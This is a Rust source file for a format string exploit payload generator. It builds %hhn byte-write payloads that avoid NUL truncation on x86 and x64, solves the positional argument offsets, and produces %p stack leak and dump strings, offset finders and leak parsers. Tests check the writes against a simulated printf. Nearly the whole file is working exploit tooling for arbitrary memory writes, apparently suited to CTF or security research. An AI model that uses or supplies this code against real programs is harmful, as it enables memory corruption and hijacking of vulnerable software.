// Format string exploit payload generator
// Automated payload construction for format string vulnerabilities

#[derive(Debug, Clone)]
pub struct FormatStringPayload {
    pub offset: usize,
    pub writes: Vec<(u64, u64)>,
    pub architecture: Architecture,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Architecture {
    X86,
    X64,
}

impl FormatStringPayload {
    pub fn new(offset: usize, arch: Architecture) -> Self {
        FormatStringPayload {
            offset,
            writes: Vec::new(),
            architecture: arch,
        }
    }

    pub fn add_write(&mut self, address: u64, value: u64) {
        self.writes.push((address, value));
    }

    pub fn generate(&self) -> Result<Vec<u8>, String> {
        if self.writes.is_empty() {
            return Err("No writes specified".to_string());
        }

        match self.architecture {
            Architecture::X64 => self.generate_x64(),
            Architecture::X86 => self.generate_x86(),
        }
    }

    fn generate_x64(&self) -> Result<Vec<u8>, String> {
        self.generate_payload(8)
    }

    fn generate_x86(&self) -> Result<Vec<u8>, String> {
        self.generate_payload(4)
    }

    /// Builds a `%hhn` byte-by-byte format-string write payload.
    ///
    /// Layout: the format string (the `%c`/`%hhn` specifiers) comes first so
    /// `printf` reads it in full, followed by pointer-aligned padding, then the
    /// table of target addresses. Placing the addresses last is essential: the
    /// NUL bytes they contain (present in every 64-bit address and in the high
    /// bytes of most 32-bit addresses) would otherwise truncate the format
    /// string before the `%hhn` conversions were reached, so no write would
    /// occur. The stack argument index of each address depends on the length of
    /// the format string, so it is solved iteratively.
    fn generate_payload(&self, ptr_size: usize) -> Result<Vec<u8>, String> {
        // Flatten each requested write into per-byte (target_address, byte) pairs.
        let mut targets: Vec<(u64, u8)> = Vec::new();
        for (addr, value) in &self.writes {
            for byte_idx in 0..ptr_size {
                let target = addr.wrapping_add(byte_idx as u64);
                let byte = ((value >> (byte_idx * 8)) & 0xFF) as u8;
                targets.push((target, byte));
            }
        }

        // Solve for the number of pointer-sized words the format string occupies.
        // Raising the word count raises the argument indices (more digits), which
        // can lengthen the format string; the stack region grows by a whole word
        // each step while the indices grow only by digits, so this converges.
        let mut fmt_words = 0usize;
        let format_string = {
            let mut solved = None;
            for _ in 0..64 {
                let arg_base = self.offset + fmt_words;
                let candidate = Self::build_write_format(&targets, arg_base);
                let needed_words = candidate.len().div_ceil(ptr_size);
                if needed_words <= fmt_words {
                    solved = Some(candidate);
                    break;
                }
                fmt_words = needed_words;
            }
            solved.ok_or_else(|| "Failed to converge format string layout".to_string())?
        };

        let mut payload = format_string.into_bytes();
        // Pad the format-string region to the solved word boundary. Padding bytes
        // are printed as literal output after the final `%hhn`, so they do not
        // affect any write; they only align the trailing address table.
        while payload.len() < fmt_words * ptr_size {
            payload.push(b'A');
        }

        // Append the target addresses, pointer-sized and little-endian.
        for (target, _) in &targets {
            if ptr_size == 8 {
                payload.extend_from_slice(&target.to_le_bytes());
            } else {
                payload.extend_from_slice(&(*target as u32).to_le_bytes());
            }
        }

        Ok(payload)
    }

    /// Builds the `%<pad>c%<arg>$hhn` sequence writing each target byte in order.
    /// `arg_base` is the stack argument index of the first target address.
    fn build_write_format(targets: &[(u64, u8)], arg_base: usize) -> String {
        let mut format_string = String::new();
        let mut written: u64 = 0;
        for (index, (_, byte)) in targets.iter().enumerate() {
            // %hhn writes the low byte of the running output count, so advance the
            // count modulo 256 to reach any byte value regardless of ordering.
            let delta = ((*byte as u64) + 256 - (written % 256)) % 256;
            if delta > 0 {
                format_string.push_str(&format!("%{}c", delta));
            }
            format_string.push_str(&format!("%{}$hhn", arg_base + index));
            written += delta;
        }
        format_string
    }

    pub fn generate_leak(&self, target_offset: usize) -> String {
        format!("%{}$p", self.offset + target_offset)
    }

    pub fn generate_stack_dump(&self, count: usize) -> String {
        (0..count)
            .map(|i| format!("%{}$p", self.offset + i))
            .collect::<Vec<_>>()
            .join(".")
    }
}

pub fn create_format_string_payload(
    offset: usize,
    writes: Vec<(u64, u64)>,
    arch: Architecture,
) -> Result<Vec<u8>, String> {
    let mut payload = FormatStringPayload::new(offset, arch);

    for (addr, value) in writes {
        payload.add_write(addr, value);
    }

    payload.generate()
}

pub fn find_format_string_offset(output: &str) -> Option<usize> {
    for i in 1..100 {
        let marker = format!("AAAA{:08x}", i);
        if output.contains(&marker) || output.contains(&format!("{:08X}", i)) {
            return Some(i);
        }
    }

    None
}

pub fn analyze_format_string_leak(output: &str) -> Vec<u64> {
    let mut leaks = Vec::new();

    // Collect every 0x-prefixed hex value in the output, whether the leaks are
    // separated by '.' (e.g. %p.%p output) or embedded in surrounding text.
    for token in output.split(|c: char| c.is_whitespace() || c == '.') {
        let trimmed = token.trim_matches(|c: char| !c.is_ascii_alphanumeric());
        if let Some(hex) = trimmed
            .strip_prefix("0x")
            .or_else(|| trimmed.strip_prefix("0X"))
        {
            if !hex.is_empty() {
                if let Ok(value) = u64::from_str_radix(hex, 16) {
                    leaks.push(value);
                }
            }
        }
    }

    leaks
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_format_string_payload_x64() {
        let mut payload = FormatStringPayload::new(6, Architecture::X64);
        // Use ascending byte values to avoid format string byte ordering limitation
        // 0x0807060504030201 = bytes [01, 02, 03, 04, 05, 06, 07, 08] (fully ascending for 64-bit)
        payload.add_write(0x601020, 0x0807060504030201);

        let result = payload.generate();
        if let Err(e) = &result {
            panic!("Generation failed: {}", e);
        }

        let data = result.unwrap();
        assert!(data.len() > 0);
    }

    #[test]
    fn test_format_string_payload_x86() {
        let mut payload = FormatStringPayload::new(4, Architecture::X86);
        payload.add_write(0x804a000, 0x41414141);

        let result = payload.generate();
        assert!(result.is_ok());
    }

    #[test]
    fn test_leak_generation() {
        let payload = FormatStringPayload::new(6, Architecture::X64);
        let leak = payload.generate_leak(10);
        assert_eq!(leak, "%16$p");
    }

    #[test]
    fn test_stack_dump() {
        let payload = FormatStringPayload::new(6, Architecture::X64);
        let dump = payload.generate_stack_dump(5);
        assert_eq!(dump, "%6$p.%7$p.%8$p.%9$p.%10$p");
    }

    /// Minimal glibc-style `printf` interpreter for verification: processes the
    /// payload's leading format string (up to the first NUL) and returns the byte
    /// each `%hhn` writes. `%<N>c` advances the output count by N; `%<M>$hhn`
    /// stores the low byte of the count at the address held in positional arg M.
    fn simulate_writes(
        payload: &[u8],
        offset: usize,
        ptr_size: usize,
    ) -> std::collections::HashMap<u64, u8> {
        // Map each pointer-sized word of our buffer to its positional argument.
        let mut args: std::collections::HashMap<usize, u64> = std::collections::HashMap::new();
        for (w, chunk) in payload.chunks_exact(ptr_size).enumerate() {
            let mut val = 0u64;
            for (b, &byte) in chunk.iter().enumerate() {
                val |= (byte as u64) << (b * 8);
            }
            args.insert(offset + w, val);
        }
        let fmt_end = payload
            .iter()
            .position(|&b| b == 0)
            .unwrap_or(payload.len());
        let fmt = std::str::from_utf8(&payload[..fmt_end]).expect("format string is ascii");
        let bytes = fmt.as_bytes();
        let mut mem: std::collections::HashMap<u64, u8> = std::collections::HashMap::new();
        let mut count: u64 = 0;
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] != b'%' {
                count += 1;
                i += 1;
                continue;
            }
            i += 1;
            if i < bytes.len() && bytes[i] == b'%' {
                count += 1;
                i += 1;
                continue;
            }
            let num_start = i;
            while i < bytes.len() && bytes[i].is_ascii_digit() {
                i += 1;
            }
            let num: u64 = fmt[num_start..i].parse().unwrap_or(0);
            if i < bytes.len() && bytes[i] == b'c' {
                count += num;
                i += 1;
            } else if i < bytes.len() && bytes[i] == b'$' {
                i += 1;
                assert!(
                    fmt[i..].starts_with("hhn"),
                    "only %hhn conversions expected"
                );
                let addr = *args
                    .get(&(num as usize))
                    .expect("positional arg present on stack");
                mem.insert(addr, (count & 0xff) as u8);
                i += 3;
            }
        }
        mem
    }

    fn assert_payload_writes(
        offset: usize,
        arch: Architecture,
        ptr_size: usize,
        addr: u64,
        value: u64,
    ) {
        let mut p = FormatStringPayload::new(offset, arch);
        p.add_write(addr, value);
        let payload = p.generate().expect("payload generation succeeds");

        // Every %hhn specifier must sit before the first NUL byte (the address
        // table), proving the addresses no longer truncate the format string.
        let fmt_end = payload
            .iter()
            .position(|&b| b == 0)
            .unwrap_or(payload.len());
        let fmt = std::str::from_utf8(&payload[..fmt_end]).expect("ascii format region");
        assert_eq!(
            fmt.matches("$hhn").count(),
            ptr_size,
            "one %hhn per target byte"
        );

        let mem = simulate_writes(&payload, offset, ptr_size);
        for byte_idx in 0..ptr_size as u64 {
            let target = addr + byte_idx;
            let expected = ((value >> (byte_idx * 8)) & 0xFF) as u8;
            assert_eq!(
                mem.get(&target).copied(),
                Some(expected),
                "byte {} at {:#x} should be {:#x}",
                byte_idx,
                target,
                expected
            );
        }
    }

    #[test]
    fn test_x64_payload_writes_land_and_are_null_safe() {
        // Interior and trailing NUL bytes, non-ascending ordering.
        assert_payload_writes(6, Architecture::X64, 8, 0x601020, 0x0000_7fff_dead_beef);
        assert_payload_writes(6, Architecture::X64, 8, 0x404040, 0xdeadbeef);
    }

    #[test]
    fn test_x86_payload_writes_land_and_are_null_safe() {
        assert_payload_writes(4, Architecture::X86, 4, 0x0804_a000, 0x41424344);
    }

    #[test]
    fn test_analyze_leak() {
        let output = "0x7ffd12345678.0x400000.0x7f1234567890";
        let leaks = analyze_format_string_leak(output);
        assert_eq!(leaks.len(), 3);
        assert_eq!(leaks[0], 0x7ffd12345678);
    }
}
